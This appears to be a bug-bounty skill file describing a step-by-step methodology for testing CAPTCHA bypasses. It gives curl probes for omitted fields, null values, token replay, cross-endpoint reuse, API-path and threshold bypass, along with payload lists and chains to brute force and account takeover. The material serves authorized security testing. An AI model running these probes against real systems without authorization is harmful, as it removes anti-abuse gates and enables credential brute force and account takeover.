---
name: hunt-captcha-bypass
description: "Hunt CAPTCHA Bypass — 6 distinct patterns: (1) CAPTCHA field simply omitted from the request (server-side validation absent), (2) CAPTCHA token replayed from a solved challenge (no single-use enforcement), (3) CAPTCHA response accepted on a different endpoint than it was solved on (no binding to action/session), (4) static or predictable CAPTCHA values accepted (e.g. '0', 'null', empty string), (5) audio/accessibility CAPTCHA trivially solvable programmatically, (6) CAPTCHA only enforced after N failures (first N requests bypass it). Detection: intercept a successful form submission, remove the CAPTCHA field entirely, replay — if it still succeeds, server-side validation is absent. Medium severity standalone; High when it removes the only rate-limit gate protecting a login, registration, or payment endpoint."
sources: public_research, operator_experience
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "g-recaptcha-response, captcha, captcha_token, h-captcha-response fields in forms"
  - "login, registration, password reset, contact form endpoints"
  - "CAPTCHA widget visible on any state-changing page"
requires:
  - "endpoint protected by a CAPTCHA challenge"
skip_if:
  - "no CAPTCHA present on any endpoint"
related_skills:
  hunt-brute-force: "CAPTCHA is often the only rate-limit gate; bypass unlocks brute force"
  hunt-forgot-password: "reset endpoints sometimes protected by CAPTCHA only"
  hunt-race-condition: "race the CAPTCHA validation window (submit before token revoked)"

## GRAPH

### 1. OMIT_CAPTCHA_FIELD
type: probe
action: "POST the form with ALL fields EXCEPT the CAPTCHA field"
run: |
  # First, capture field name from the form
  curl -s "https://$TARGET/$ENDPOINT" | grep -ioE '(g-recaptcha-response|captcha|captcha_token|h-captcha-response|captcha_answer)'
  # Submit without CAPTCHA field
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
    -d '{"email":"test@example.com","password":"test123"}'
  # Compare against baseline with valid CAPTCHA
pass: "action succeeds without CAPTCHA field (200/redirect/success)" → 7. WRITE_FINDING
fail: "server rejects with CAPTCHA error" → 2. EMPTY_NULL_VALUE

### 2. EMPTY_NULL_VALUE
type: probe
action: "Include CAPTCHA field with empty, null, 0, or undefined value"
run: |
  for VAL in "" "null" "0" "undefined" "true"; do
    RESP=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://$TARGET/$ENDPOINT" \
      -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
      -d "{\"email\":\"test@example.com\",\"password\":\"test\",\"captcha\":\"$VAL\"}")
    echo "captcha=$VAL → $RESP"
  done
pass: "any empty/null value accepted" → 7. WRITE_FINDING
fail: "all rejected" → 3. REPLAY_TOKEN

### 3. REPLAY_TOKEN
type: probe
action: "Solve one CAPTCHA, capture the token, replay it on a second submission"
run: |
  # Step 1: Solve CAPTCHA normally, capture the g-recaptcha-response token from the POST
  # SOLVED_TOKEN="<captured from first legitimate submission>"
  # Step 2: Submit a second request with the SAME token
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
    -d "{\"email\":\"test2@example.com\",\"password\":\"test\",\"g-recaptcha-response\":\"$SOLVED_TOKEN\"}"
pass: "second submission with same token succeeds → token not single-use" → 7. WRITE_FINDING
fail: "second submission rejected" → 4. CROSS_ENDPOINT

### 4. CROSS_ENDPOINT
type: probe
action: "Use a CAPTCHA token solved on one endpoint against a different endpoint"
run: |
  # Solve CAPTCHA on /login, use token on /register or /forgot-password
  curl -s -X POST "https://$TARGET/api/register" \
    -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
    -d "{\"email\":\"test@example.com\",\"captcha\":\"$SOLVED_TOKEN\"}"
pass: "token accepted on different endpoint → no action binding" → 7. WRITE_FINDING
fail: "rejected" → 5. API_PATH_BYPASS

### 5. API_PATH_BYPASS
type: probe
action: "Try the same action via API path that may lack CAPTCHA enforcement"
run: |
  # Web form has CAPTCHA, but API endpoint may not
  curl -s -X POST "https://$TARGET/api/register" \
    -H "Content-Type: application/json" \
    -d '{"email":"test@example.com","password":"test123"}'
  # Also try mobile API path
  curl -s -X POST "https://$TARGET/api/v2/register" \
    -H "Content-Type: application/json" \
    -d '{"email":"test@example.com","password":"test123"}'
pass: "API accepts the action without any CAPTCHA" → 7. WRITE_FINDING
fail: "all paths require CAPTCHA" → 6. THRESHOLD_BYPASS

### 6. THRESHOLD_BYPASS
type: probe
action: "Test if CAPTCHA only appears after N failures — first N requests bypass it"
run: |
  for i in $(seq 1 10); do
    RESP=$(curl -s -o /tmp/captcha_test -w "%{http_code}" -X POST "https://$TARGET/$ENDPOINT" \
      -H "Content-Type: application/json" -H "Cookie: $SESSION_COOKIE" \
      -d '{"email":"test@example.com","password":"wrong"}')
    HAS_CAPTCHA=$(grep -c 'captcha\|recaptcha\|hcaptcha' /tmp/captcha_test)
    echo "Attempt $i: status=$RESP captcha_in_response=$HAS_CAPTCHA"
  done
  # If CAPTCHA only appears after attempt N, first N-1 attempts are unprotected
pass: "CAPTCHA absent for first N attempts → threshold bypass" → 7. WRITE_FINDING
fail: "CAPTCHA required from first attempt" → 8. NOT_VULNERABLE

### 7. WRITE_FINDING
type: report
severity: Medium
title: "CAPTCHA Bypass — {pattern} on {endpoint}"
evidence:
  - "successful state-changing action completed without valid CAPTCHA token"
  - "comparison: baseline with CAPTCHA vs bypass without"
  - "for replay: same token accepted twice (timestamps in both responses)"
escalate:
  - "CAPTCHA bypass + login endpoint = brute force gate removed → hunt-brute-force (High/Critical)"
  - "CAPTCHA bypass + registration = account farming"
  - "CAPTCHA bypass + password reset = token flooding → hunt-forgot-password"
note: "Medium standalone. High when it's the only gate protecting login/OTP. Critical when it enables full OTP brute → ATO"

### 8. NOT_VULNERABLE
type: report
severity: none
action: "CAPTCHA enforcement is server-side and robust. Record and move on."

## PAYLOADS

### omit_patterns
context: "Common CAPTCHA field names to omit or empty"
values: |
  g-recaptcha-response
  h-captcha-response
  captcha
  captcha_token
  captcha_answer
  recaptcha_token
  cf-turnstile-response

### empty_values
context: "Values that bypass presence-only validation"
values: |
  (empty string)
  null
  0
  undefined
  true
  []
  {}

### concurrent_burst
context: "For sliding-window rate-based CAPTCHA triggers"
values: |
  Fire N requests CONCURRENTLY (not sequentially) to satisfy
  sliding-window counter. Sequential pace cannot hit N within T.
  Use concurrent request tooling with N >= required count.

## VALIDATION

Before reporting:
1. State-changing action COMPLETED without valid CAPTCHA (account created, login succeeded, form submitted)
2. Comparison against baseline with valid CAPTCHA confirms the bypass
3. For replay: timestamps prove the token was used twice

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| CAPTCHA bypass on login | hunt-brute-force | Credential brute force gate removed |
| CAPTCHA bypass on registration | hunt-business-logic | Account farming / spam at scale |
| CAPTCHA bypass on password reset | hunt-forgot-password | Token flooding / brute force |
| CAPTCHA bypass on OTP verification | hunt-ato | MFA bypass → ATO |
